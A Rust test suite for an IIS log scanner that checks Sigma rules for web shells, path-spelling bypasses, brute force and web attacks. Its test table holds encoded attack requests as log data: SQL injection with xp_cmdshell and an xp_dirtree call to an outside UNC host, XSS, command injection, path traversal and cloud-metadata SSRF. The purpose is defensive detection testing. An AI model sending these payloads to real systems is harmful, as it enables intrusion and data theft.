            ids.contains(&id)
                .then(|| (id.to_owned(), r["SourceLine"].as_u64().unwrap()))
        })
        .collect()
}

#[test]
fn iis2heal_payload_status_and_path_rules_match_their_source_lines() {
    let alerts = scan_site("W3SVC1", IIS2HEAL_LOG);
    let ours = [
        NEMESIIS_PAYLOAD,
        NEMESIIS_2XX,
        NEMESIIS_SLOW_ERROR,
        WEB_SHELL_200_206,
        WEB_SHELL_REQUEST,
        NEMESIIS_SCANNER,
        BYPASS_SPELLING,
        BYPASS_CORRELATION,
    ];
    let found = selected_alerts(&alerts, &ours);
    assert_eq!(
        found,
        expected(&[
            (NEMESIIS_PAYLOAD, &[2, 3, 4, 5, 6, 18]),
            (NEMESIIS_2XX, &[2, 18]),
            (NEMESIIS_SLOW_ERROR, &[4]),
            (WEB_SHELL_200_206, &[7]),
            (WEB_SHELL_REQUEST, &[8]),
            (NEMESIIS_SCANNER, &[10]),
            (BYPASS_SPELLING, &[12, 22]),
            (BYPASS_CORRELATION, &[11, 12, 16, 17]),
        ])
    );
    // No rule at all fires on the search query with typographic quotes.
    assert!(alerts.iter().all(|r| r["SourceLine"] != 19));
    let level = |id: &str| {
        alerts.iter().find(|r| r["RuleID"] == id).unwrap()["Level"]
            .as_str()
            .unwrap()
            .to_owned()
    };
    assert_eq!(level(NEMESIIS_2XX), "high");
    assert_eq!(level(BYPASS_CORRELATION), "high");
    let correlation = alerts
        .iter()
        .find(|r| r["RuleID"] == BYPASS_CORRELATION)
        .unwrap();
    assert!(
        correlation["RuleSource"]
            .as_str()
            .unwrap()
            .contains("github.com/axoncs/IIS2heal")
    );
    assert!(
        correlation["RuleAuthor"]
            .as_str()
            .unwrap()
            .contains("Axon Consulting Services")
    );
    // The correlation's base rules are not alerts on their own.
    assert!(alerts.iter().all(|r| r["Level"] != "informational"));
}

#[test]
fn iis2heal_distinguishes_requests_from_execution_and_classifies_http_ranges() {
    let mut log =
        String::from("#Fields: date time c-ip cs-uri-stem cs-uri-query sc-status time-taken\n");
    // Legitimate searches and articles can use the exact name of the vulnerability.
    for (stem, query) in [("/search.aspx", "q=NEMESIIS"), ("/kb/NEMESIIS", "-")] {
        log.push_str(&format!(
            "2026-12-10 09:00:00 192.0.2.1 {stem} {query} 200 80\n"
        ));
    }
    // A harmless VB directive exercises the status checks without executing anything.
    let codes = [
        199, 200, 202, 206, 207, 226, 299, 300, 302, 304, 400, 403, 404, 500, 599, 600,
    ];
    for code in codes {
        log.push_str(&format!(
            "2026-12-10 09:01:00 192.0.2.2 /x/#Const+P=1 - {code} 80\n"
        ));
        log.push_str(&format!(
            "2026-12-10 09:02:00 192.0.2.3 /nx.aspx - {code} 80\n"
        ));
    }
    let alerts = scan_site("W3SVC1", &log);
    assert!(alerts.iter().all(|r| r["SourceLine"].as_u64().unwrap() > 3));
    let codes_for = |id: &str| {
        alerts
            .iter()
            .filter(|r| r["RuleID"] == id)
            .map(|r| r["Status"].as_str().unwrap().parse::<u16>().unwrap())
            .collect::<Vec<_>>()
    };
    assert_eq!(codes_for(NEMESIIS_2XX), [200, 202, 206, 207, 226, 299]);
    assert_eq!(codes_for(NEMESIIS_SLOW_ERROR), [300, 302, 500, 599]);
    assert_eq!(codes_for(WEB_SHELL_200_206), [200, 206]);
    assert_eq!(
        codes_for(WEB_SHELL_REQUEST),
        [
            199, 202, 207, 226, 299, 300, 302, 304, 400, 403, 404, 500, 599, 600
        ]
    );
    assert!(
        alerts
            .iter()
            .filter(|r| r["RuleID"] == WEB_SHELL_REQUEST)
            .all(|r| r["Level"] == "low")
    );
}

#[test]
fn changed_paths_need_a_distinct_stem_and_an_explicit_username_dash() {
    let alerts = scan_site(
        "W3SVC1",
        concat!(
            "#Fields: date time c-ip cs-uri-stem cs-uri-query sc-status cs-username\n",
            // Identical path with different queries. No change in spelling.
            "2026-12-10 09:00:00 192.0.2.1 /team//report.aspx a=1 302 -\n",
            "2026-12-10 09:00:01 192.0.2.1 /team//report.aspx a=2 200 -\n",
            // The first response predates the only denial using a different path.
            "2026-12-10 09:00:02 192.0.2.1 /team/report.aspx - 403 -\n",
            "2026-12-10 09:00:03 192.0.2.1 /team//report.aspx - 200 -\n",
            // Both spellings can be unusual.
            "2026-12-10 09:00:04 192.0.2.2 /team//report.aspx - 401 -\n",
            "2026-12-10 09:00:05 192.0.2.2 /team/report.aspx. - 200 -\n",
            // An authenticated request and a query carrying other indicators are excluded.
            "2026-12-10 09:00:06 192.0.2.3 /team/report.aspx - 401 -\n",
            "2026-12-10 09:00:07 192.0.2.3 /team/report.aspx. - 200 alice\n",
            "2026-12-10 09:00:08 192.0.2.3 /team/report.aspx. q=Shared+Sub+New 200 -\n",
            // A header change removes cs-username. This is different from a logged dash.
            "#Fields: date time c-ip cs-uri-stem cs-uri-query sc-status\n",
            "2026-12-10 09:00:09 192.0.2.3 /team/report.aspx. - 200\n",
        ),
    );
    let found = selected_alerts(&alerts, &[BYPASS_SPELLING, BYPASS_CORRELATION]);
    assert_eq!(
        found,
        expected(&[(BYPASS_CORRELATION, &[4, 5, 6, 7]), (BYPASS_SPELLING, &[7]),])
    );
}

#[test]
fn path_change_can_bridge_overlapping_sigma_windows() {
    // Only the 00:10 refusal and the 00:33 response form a changed pair inside 30 minutes.
    let alerts = scan_site(
        "W3SVC5",
        concat!(
            "#Fields: date time c-ip cs-uri-stem cs-username sc-status\n",
            "2026-01-01 00:00:00 192.0.2.1 /team//item.aspx - 403\n",
            "2026-01-01 00:05:00 192.0.2.1 /team//item.aspx - 200\n",
            "2026-01-01 00:10:00 192.0.2.1 /team//item.aspx - 403\n",
            "2026-01-01 00:15:00 192.0.2.1 /team//item.aspx - 200\n",
            "2026-01-01 00:25:00 192.0.2.1 /team/item.aspx. - 403\n",
            "2026-01-01 00:33:00 192.0.2.1 /team/item.aspx. - 200\n",
            "2026-01-01 00:45:00 192.0.2.1 /team/item.aspx. - 200\n",
        ),
    );
    let lines: Vec<_> = alerts
        .iter()
        .filter(|r| r["RuleID"] == BYPASS_CORRELATION)
        .map(|r| r["SourceLine"].as_u64().unwrap())
        .collect();
    assert_eq!(lines, [4, 7]);
}

#[test]
fn central_w3c_requires_site_identity_for_correlations_only() {
    let alerts = scan_site(
        "W3SVC",
        concat!(
            "#Fields: date time c-ip cs-uri-stem cs-username sc-status sc-win32-status\n",
            "2026-12-10 09:00:00 192.0.2.1 /a.aspx - 403 0\n",
            "2026-12-10 09:00:01 192.0.2.1 /a.aspx. - 200 0\n",
            "2026-12-10 09:00:02 192.0.2.2 /WEB~1.CON - 404 0\n",
            "2026-12-10 09:00:03 192.0.2.2 /asset - 206 0\n",
            "#Fields: date time c-ip cs-uri-stem cs-username sc-status sc-win32-status s-sitename\n",
            "2026-12-10 09:00:04 192.0.2.1 /b.aspx - 403 0 W3SVC1\n",
            "2026-12-10 09:00:05 192.0.2.1 //b.aspx - 200 0 W3SVC2\n",
            "2026-12-10 09:00:06 192.0.2.1 //b.aspx - 200 0 W3SVC1\n",
            "2026-12-10 09:00:07 192.0.2.2 /WEB~1.CON - 404 0 W3SVC2\n",
            "2026-12-10 09:00:08 192.0.2.2 /asset - 206 0 W3SVC1\n",
            "2026-12-10 09:00:09 192.0.2.2 /asset - 206 0 W3SVC2\n",
        ),
    );
    let found = selected_alerts(
        &alerts,
        &[
            BYPASS_CORRELATION,
            IIS2BLEED_CORRELATION,
            SHORT_NAME_RULE,
            BYPASS_SPELLING,
        ],
    );
    assert_eq!(
        found,
        expected(&[
            (BYPASS_CORRELATION, &[7, 9]),
            (IIS2BLEED_CORRELATION, &[10, 12]),
            (SHORT_NAME_RULE, &[4, 10]),
            (BYPASS_SPELLING, &[3]),
        ])
    );
}

#[test]
fn httperr_directive_filter_preserves_recovered_site_log_matches() {
    // A UTF-8 line separator misread as Windows-1252 starts with a letter.
    // Only the recovered view has a word boundary after ExternalSource.
    let log = concat!(
        "#Fields: date time c-ip cs-method cs-uri-stem sc-status\n",
        "2026-01-01 01:01:01 192.0.2.3 GET /ref/#End+ExternalSource\u{e2}\u{20ac}\u{a8}note 400\n",
    );
    let alerts = scan_site("W3SVC1", log);
    assert!(
        alerts
            .iter()
            .any(|r| r["RuleID"] == NEMESIIS_PAYLOAD && r["LogType"] == "IIS"),
        "{alerts:?}"
    );
}

#[cfg(target_os = "linux")]
#[test]
fn differently_encoded_evidence_paths_cannot_create_a_correlation() {
    use std::{ffi::OsStr, os::unix::ffi::OsStrExt};
    let dir = tempdir().unwrap();
    let logs = dir.path().join("logs");
    let out = dir.path().join("out");
    for (folder, data) in [
        (b"host-\xfe", "10:00:00 /docs.aspx 403"),
        (b"host-\xff", "10:00:01 /docs.aspx. 200"),
    ] {
        let src = logs.join(OsStr::from_bytes(folder)).join("W3SVC1");
        fs::create_dir_all(&src).unwrap();
        fs::write(src.join("site.log"),format!("#Fields: date time cs-uri-stem sc-status cs-username c-ip\n2026-01-01 {data} - 192.0.2.1\n")).unwrap();
    }
    success(
        Command::new(env!("CARGO_BIN_EXE_juntei"))
            .args(["parse-file", "iis", "--sigma", "-t", "jsonl", "-d"])
            .arg(&logs)
            .arg("-o")
            .arg(&out)
            .output()
            .unwrap(),
    );
    let requests = rows(&out, "Requests", "jsonl");
    assert_eq!(requests.len(), 2);
    assert_ne!(requests[0]["SourceFile"], requests[1]["SourceFile"]);
    assert_eq!(alert_lines(&out), expected(&[(BYPASS_SPELLING, &[2])]));
}

#[test]
fn regeorg_requires_two_logged_nulls_not_omitted_columns() {
    const RULE_ID: &str = "2ea44a60-cfda-11ea-87d0-0242ac130003";
    // The null checks belong to the upstream rule. Keep the distinction
    // between a logged dash and a field the site never recorded.
    let log = concat!(
        "#Fields: cs-method cs-uri-stem cs-uri-query cs(User-Agent) cs(Referer) sc-status\n",
        "POST /test cmd=read - - 200\n",
        "POST /test cmd=read Browser - 200\n",
        "POST /test cmd=read - intranet 200\n",
        "GET /test cmd=read - - 200\n",
        "POST /test action=view - - 200\n",
        "#Fields: cs-method cs-uri-stem cs-uri-query cs(User-Agent) sc-status\n",
        "POST /test cmd=read - 200\n",
        "#Fields: cs-method cs-uri-stem cs-uri-query sc-status\n",
        "POST /test cmd=read 200\n",
        "#Fields: cs-referrer cs-user-agent cs-method cs-uri-stem cs-uri-query sc-status\n",
        "- - POST /test cmd=read 200\n",
    );
    let alerts = scan_site("W3SVC1", log);
    let lines = alerts
        .iter()
        .filter(|r| r["RuleID"] == RULE_ID)
        .map(|r| r["SourceLine"].as_u64().unwrap())
        .collect::<Vec<_>>();
    assert_eq!(lines, [2, 12]);
}

const SQLI: &str = "2a16c189-607d-498b-9d98-b889395b4261";
const MSSQL_COMMAND: &str = "49d9919e-6646-435a-ad26-e0b5191cfa50";
const XSS: &str = "6604ed87-0a29-426f-a675-59a1842e2598";
const COMMAND_INJECTION: &str = "e2327799-5bb9-4da5-8622-1ae78aa39780";
const PATH_TRAVERSAL: &str = "69d8ae92-5b1d-4dee-ad1b-4d08eac8ae67";
const SSRF: &str = "0cebaba6-438f-4a2a-acdd-d5e1fc83dc81";
const SENSITIVE_FILE: &str = "ab9f3a6c-9c1d-4a02-85b0-d60af7298a76";
const UPLOAD_SCRIPT: &str = "76a9fcb7-278a-4086-a069-ff8a4679038b";
const WEBDAV: &str = "18251158-39bb-4a53-a6f4-6128a9549764";
const SCANNER_AGENT: &str = "628cc8d8-1c17-4af7-ad90-5c9fc4465058";
const FORCED_BROWSING: &str = "6f97c1b5-2c13-4d52-bf5a-09f2de81f8ae";
const BRUTE_FORCE: &str = "453739b3-74b2-419a-baa1-c6947e09c4e5";
const WEBDAV_MOVE_OR_COPY: &str = "3fa01881-8893-4cce-a0e2-c473b65440a2";
const EXCHANGE_ROUTE: &str = "03e19001-c6f0-448c-b62e-d93560c108bc";
const EXCHANGE_POST: &str = "c97dc2ea-ffb5-4dee-be9e-52a0f963b7f3";
const SHAREPOINT_TOOLPANE: &str = "93ae6b30-6742-40e6-bbc2-88836e2ec2d0";
const SHAREPOINT_SPINSTALL: &str = "4db57236-f133-433f-abc0-211b8a873040";
const SHORT_NAME_PROBE: &str = "cea65448-fdf9-4727-886c-c9101b8b4550";
const F5_POST: &str = "84128bad-b12a-4683-8024-b0ca4db72be4";
const WEB_ATTACK_RULES: &[&str] = &[
    SQLI,
    MSSQL_COMMAND,
    XSS,
    COMMAND_INJECTION,
    PATH_TRAVERSAL,
    SSRF,
    SENSITIVE_FILE,
    UPLOAD_SCRIPT,
    WEBDAV,
    SCANNER_AGENT,
    FORCED_BROWSING,
    BRUTE_FORCE,
    WEBDAV_MOVE_OR_COPY,
    EXCHANGE_ROUTE,
    EXCHANGE_POST,
    SHAREPOINT_TOOLPANE,
    SHAREPOINT_SPINSTALL,
    SHORT_NAME_PROBE,
    F5_POST,
];

/// Write one W3C log and return the web attack alerts by rule and line.
fn web_attack_alerts(name: &str, log: &str) -> BTreeSet<(String, u64)> {
    let dir = tempdir().unwrap();
    let file = dir.path().join(name);
    fs::write(&file, log).unwrap();
    let out = dir.path().join("out");
    success(run(&file, &out, &["-t", "jsonl", "--sigma"]));
    alert_lines(&out)
        .into_iter()
        .filter(|(id, _)| WEB_ATTACK_RULES.contains(&id.as_str()))
        .collect()
}

#[test]
fn web_attack_rules_match_decoded_payloads_and_skip_lookalikes() {
    const AGENT: &str = "Mozilla/5.0+(Windows+NT+10.0;+Win64;+x64)";
    // Request, status, user agent (None = a browser) and the rules it should trigger.
    let cases: &[(&str, u16, Option<&str>, &[&str])] = &[
        // SQL injection, also double-encoded. An ordinary 404 is suppressed.
        (
            "GET /item.aspx id=1%27+or+%271%27%3D%271",
            200,
            None,
            &[SQLI],
        ),
        (
            "GET /item.aspx id=1+UNION+ALL+SELECT+NULL%2CNULL--",
            500,
            None,
            &[SQLI],
        ),
        (
            "GET /item.aspx id=1%2F**%2Funion%2F**%2Fselect%2F**%2F1",
            200,
            None,
            &[SQLI],
        ),
        (
            "GET /item.aspx id=1%253BWAITFOR%2520DELAY%2520%25270%253A0%253A5%2527--",
            200,
            None,
            &[SQLI],
        ),
        ("GET /item.aspx id=1+AND+5717%3D5717", 200, None, &[SQLI]),
        (
            "GET /item.aspx id=1+AND+1%3DCONVERT(INT%2C%40%40version)",
            500,
            None,
            &[SQLI],
        ),
        ("GET /item.aspx id=1%27+OR+1%3D1--+-", 404, None, &[]),
        (
            "GET /item.aspx id=1%3BEXEC+xp_cmdshell+%27whoami%27--",
            200,
            None,
            &[SQLI, MSSQL_COMMAND],
        ),
        (
            "GET /item.aspx id=1%27%3Bexec+master..xp_dirtree+%27%5C%5C198.51.100.9%5Cx%27--",
            500,
            None,
            &[SQLI, MSSQL_COMMAND],
        ),
        ("GET /search.aspx q=union+station+parking", 200, None, &[]),
        ("GET /search.aspx q=o%27brien+and+family", 200, None, &[]),
        ("GET /search.aspx q=sleep+(8+hours)", 200, None, &[]),
        (
            "GET /search.aspx q=select+a+plan+from+the+list",
            200,
            None,
            &[],
        ),
        // Cross-site scripting.
        (
            "GET /search.aspx q=%3Cscript%3Ealert(1)%3C%2Fscript%3E",
            500,
            None,
            &[XSS],
        ),
        (
            "GET /search.aspx q=%22%3E%3Csvg%2Fonload%3Dalert(1)%3E",
            200,
            None,
            &[XSS],
        ),
        (
            "GET /search.aspx q=%27+onmouseover%3D%27alert(1)",
            200,
            None,
            &[XSS],
        ),
        (
            "GET /search.aspx q=%253Cimg%2520src%253Dx%2520onerror%253Dprompt(1)%253E",
            200,
            None,
            &[XSS],
        ),
        (
            "GET /search.aspx q=javascript%3Aalert%601%60",
            200,
            None,
            &[XSS],
        ),
        (
            "GET /search.aspx q=javascript+the+good+parts",
            200,
            None,
            &[],
        ),
        ("GET /search.aspx q=email+alert+settings", 200, None, &[]),
        // OS command injection and web shell commands.
        (
            "GET /item.aspx id=1%3Bwhoami",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /item.aspx id=1%7Cipconfig+%2Fall",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /item.aspx id=1%26%26net+user",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /item.aspx id=powershell+-nop+-enc+SQBFAFgA",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /item.aspx id=%24(whoami)",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /uploads/avatar.aspx cmd=net+localgroup+administrators",
            200,
            None,
            &[COMMAND_INJECTION, UPLOAD_SCRIPT],
        ),
        (
            "GET /files/view.aspx c=%27hostname%27",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /files/view.aspx c=tasklist+%2Fsvc",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /files/view.aspx c=dir+C%3A%5CWindows%5CTemp",
            500,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /files/view.aspx c=C%3A%5CUsers%5CPublic%5Ct.exe+-c+%22whoami%22",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        (
            "GET /files/view.aspx c=wmic+service+get+name%2Cstartname",
            200,
            None,
            &[COMMAND_INJECTION],
        ),
        ("GET /search.aspx q=hostname+lookup", 200, None, &[]),
        ("GET /search.aspx q=net+user+guide", 200, None, &[]),
        ("GET /search.aspx q=how+to+use+whoami", 200, None, &[]),
        ("GET /search.aspx q=x%7Cy%7Cz&sort=id", 200, None, &[]),
        (
            "GET /item.aspx id=7&returnUrl=%2Fitem.aspx%3Fid%3D8",
            200,
            None,
            &[],
        ),
        // Path traversal and file inclusion.
        (
            "GET /item.aspx id=..%2F..%2F..%2F..%2Fwindows%2Fwin.ini",
            200,
            None,
            &[PATH_TRAVERSAL],
        ),
        (
            "GET /item.aspx id=..%5C..%5Cinetpub%5Cwwwroot%5Cweb.config",
            500,
            None,
            &[PATH_TRAVERSAL],
        ),
        (
            "GET /item.aspx id=..%c0%af..%c0%afwindows%2fwin.ini",
            200,
            None,
            &[PATH_TRAVERSAL],
        ),
        (
            "GET /item.aspx id=C%3A%5Cwindows%5Cwin.ini",
            200,
            None,
            &[PATH_TRAVERSAL],
        ),
        (
            "GET /item.aspx id=readme.txt%2500.jpg",
            200,
            None,
            &[PATH_TRAVERSAL],
        ),
        (
            "GET /item.aspx id=php%3A%2F%2Ffilter%2Fconvert.base64-encode%2Fresource%3Dindex",
            200,
            None,
            &[PATH_TRAVERSAL],
        ),
        ("GET /search.aspx q=..%2Freadme.txt", 200, None, &[]),
        (
            "GET /item.aspx id=..%2F..%2F..%2Fetc%2Fpasswd",
            404,
            None,
            &[],
        ),
        // Server-side request forgery.
        (
            "GET /item.aspx url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F",
            200,
            None,
            &[SSRF],
        ),
        (
            "GET /item.aspx url=gopher%3A%2F%2F127.0.0.1%3A25%2F_HELO",
            200,
            None,
            &[SSRF],
        ),
        (
            "GET /item.aspx next=http%3A%2F%2Flocalhost%3A8080%2Fadmin",
            200,
            None,
            &[SSRF],
        ),
        (
            "GET /item.aspx next=https%3A%2F%2Fexample.org%2F",
            200,
            None,
            &[],
        ),
        // Sensitive files are reported only when served.
        ("GET /appsettings.json -", 200, None, &[SENSITIVE_FILE]),
        ("GET /backup.zip -", 200, None, &[SENSITIVE_FILE]),
        ("GET /web.config::$DATA -", 200, None, &[SENSITIVE_FILE]),
        ("GET /.git/HEAD -", 200, None, &[SENSITIVE_FILE]),
        ("GET /elmah.axd -", 200, None, &[SENSITIVE_FILE]),
        ("GET /default.aspx.txt -", 304, None, &[SENSITIVE_FILE]),
        ("GET /logs/app.log -", 206, None, &[SENSITIVE_FILE]),
        ("GET /.git/config -", 404, None, &[FORCED_BROWSING]),
        ("GET /web.config -", 404, None, &[FORCED_BROWSING]),
        ("GET /images/Thumbs.db -", 200, None, &[]),
        ("GET /downloads/setup.zip -", 200, None, &[]),
        // Scripts in upload folders, unless IIS refused them.
        (
            "POST /uploads/2026/shell.aspx -",
            500,
            None,
            &[UPLOAD_SCRIPT],
        ),
        ("GET /uploads/photo.jpg -", 200, None, &[]),
        ("GET /tmp/x.ashx -", 404, None, &[]),
        // WebDAV writes.
        ("PUT /dav/shell.aspx -", 201, None, &[WEBDAV]),
        ("PUT /dav/note.txt -", 201, None, &[]),
        ("MOVE /dav/note.txt -", 201, None, &[WEBDAV_MOVE_OR_COPY]),
        ("PUT /dav/x.aspx -", 401, None, &[]),
        // Forced browsing attempts, unless IIS served the path.
        ("GET /.git/HEAD -", 404, None, &[FORCED_BROWSING]),
        ("GET /.env -", 404, None, &[FORCED_BROWSING]),
        ("GET /web.config.bak -", 404, None, &[FORCED_BROWSING]),
        ("GET /wp-login.php -", 404, None, &[FORCED_BROWSING]),
        ("GET /phpmyadmin/ -", 404, None, &[FORCED_BROWSING]),
        ("GET /cgi-bin/test.cgi -", 403, None, &[FORCED_BROWSING]),
        ("GET /www.zip -", 404, None, &[FORCED_BROWSING]),
        ("GET /wp-login.php -", 200, None, &[]),
        ("GET /about/team.htm -", 404, None, &[]),
        // Scanner user agents, with IIS's + for spaces.
        (
            "GET /index.htm -",
            200,
            Some("Mozilla/5.0+(compatible;+Nmap+Scripting+Engine;+https://nmap.org/book/nse.html)"),
            &[SCANNER_AGENT],
        ),
        (
            "GET /index.htm -",
            200,
            Some("Fuzz+Faster+U+Fool+v2.1.0-dev"),
            &[SCANNER_AGENT],
        ),
        (
            "GET /index.htm -",
            200,
            Some("Mozilla/4.0+(Hydra)"),
            &[SCANNER_AGENT],
        ),
        ("GET /index.htm -", 200, None, &[]),
    ];
    let mut log = String::from(
        "#Fields: date time c-ip cs-method cs-uri-stem cs-uri-query sc-status cs(User-Agent)\n",
    );
    let mut want = BTreeSet::new();
    for (i, (request, status, agent, rules)) in cases.iter().enumerate() {
        let agent = agent.unwrap_or(AGENT);
        log.push_str(&format!(
            "2026-12-18 01:00:00 192.0.2.7 {request} {status} {agent}\n"
        ));
        want.extend(rules.iter().map(|id| (id.to_string(), i as u64 + 2)));
    }
    assert_eq!(web_attack_alerts("u_ex261218.log", &log), want);
}

#[test]
fn shared_rules_use_the_w3c_path_query_referrer_and_substatus() {
    // Reorder the columns and change the schema halfway through. The second
    // group models sites which do not record cs(Referer) or sc-substatus.
    let log = concat!(
        "#Fields: date time cs-method cs-uri-stem cs-uri-query cs(Referer) sc-status sc-substatus c-ip\n",
        "2026-12-18 01:00:01 POST /Autodiscover/Autodiscover.json a=%2FEWS%2FExchange.asmx - 200 0 192.0.2.1\n",
        "2026-12-18 01:00:02 POST /ecp/test.js - - 403 0 192.0.2.1\n",
        "2026-12-18 01:00:03 POST /_layouts/15/ToolPane.aspx - https://example.test/_layouts/SignOut.aspx 302 0 192.0.2.1\n",
        "2026-12-18 01:00:04 GET /_layouts/15/SPINSTALL0.aspx - - 404 0 192.0.2.1\n",
        "2026-12-18 01:00:05 GET /item.aspx id=1+UNION+SELECT+1 - 404 11 192.0.2.1\n",
        "2026-12-18 01:00:06 GET /item.aspx id=1+UNION+SELECT+1 - 404 0 192.0.2.1\n",
        "2026-12-18 01:00:07 GET /owa/auth/logon.aspx url=https%3A%2F%2Flocalhost%2Fecp%2F - 200 0 ::1\n",
        "2026-12-18 01:00:08 GET /owa/auth/logon.aspx url=https%3A%2F%2Flocalhost%2Fecp%2F - 200 0 192.0.2.1\n",
        "#Fields: date time sc-status cs-uri-query cs-uri-stem cs-method c-ip\n",
        "2026-12-18 01:00:09 404 - /docs/%2A~1%2A/a.aspx OPTIONS 192.0.2.1\n",
        "2026-12-18 01:00:10 403 - /mgmt/tm/util/bash POST 192.0.2.1\n",
        "2026-12-18 01:00:11 200 DisplayMode=Edit&a=%2FToolPane.aspx /_layouts/15/ToolPane.aspx POST 192.0.2.1\n",
        "2026-12-18 01:00:12 200 DisplayMode=Edit /_layouts/15/ToolPane.aspx POST 192.0.2.1\n",
        "2026-12-18 01:00:13 200 - /ecp/test.js GET 192.0.2.1\n",
        "2026-12-18 01:00:14 204 - /docs/summary.txt COPY 192.0.2.1\n",
        "2026-12-18 01:00:15 404 id=1+UNION+SELECT+1 /item.aspx GET 192.0.2.1\n",
    );
    let expected = [
        (EXCHANGE_ROUTE, 2),
        (EXCHANGE_POST, 3),
        (SHAREPOINT_TOOLPANE, 4),
        (SHAREPOINT_SPINSTALL, 5),
        (SQLI, 6),
        (SSRF, 9),
        (SHORT_NAME_PROBE, 11),
        (F5_POST, 12),
        (SHAREPOINT_TOOLPANE, 13),
        (WEBDAV_MOVE_OR_COPY, 16),
    ];
    assert_eq!(
        web_attack_alerts("u_ex261218.log", log),
        expected
            .into_iter()
            .map(|(id, line)| (id.to_owned(), line))
            .collect()
    );
}

#[test]
fn web_attack_rules_skip_http_sys_errors() {
    let log = concat!(
        "#Fields: date time c-ip cs-method cs-uri sc-status s-reason\n",
        "2026-12-18 01:00:00 192.0.2.7 GET /item.aspx?id=1%27+or+%271%27%3D%271 400 BadRequest\n",
        "2026-12-18 01:00:01 192.0.2.7 GET /item.aspx?id=..%2F..%2F..%2Fwindows%2Fwin.ini 400 URL\n",
    );
    assert_eq!(web_attack_alerts("httperr1.log", log), BTreeSet::new());
}

#[test]
fn password_guessing_counts_only_failed_logons() {
    let mut log = String::from(
        "#Fields: date time c-ip cs-method cs-uri-stem cs-username sc-status sc-substatus sc-win32-status\n",
    );
    let mut line = 1;
    let mut want = BTreeSet::new();
    let mut add = |log: &mut String, ip: &str, user: &str, status: &str| {
        log.push_str(&format!(
            "2026-12-18 01:00:00 {ip} GET /secure/ {user} {status}\n"
        ));
        line += 1;
        line
    };
    // Wrong passwords until the account locks.
    for i in 0..20 {
        let status = if i < 10 { "401 1 1326" } else { "401 1 1909" };
        want.insert((
            BRUTE_FORCE.to_owned(),
            add(&mut log, "192.0.2.30", "-", status),
        ));
    }
    // One fewer failure, and NTLM handshakes that end in success.
    for _ in 0..19 {
        add(&mut log, "192.0.2.31", "-", "401 1 1326");
    }
    for _ in 0..30 {
        add(&mut log, "192.0.2.32", "-", "401 2 5");
        add(&mut log, "192.0.2.32", "-", "401 1 2148074254");
        add(&mut log, "192.0.2.32", r"CONTOSO\user", "200 0 0");
    }
    assert_eq!(web_attack_alerts("u_ex261218.log", &log), want);
}
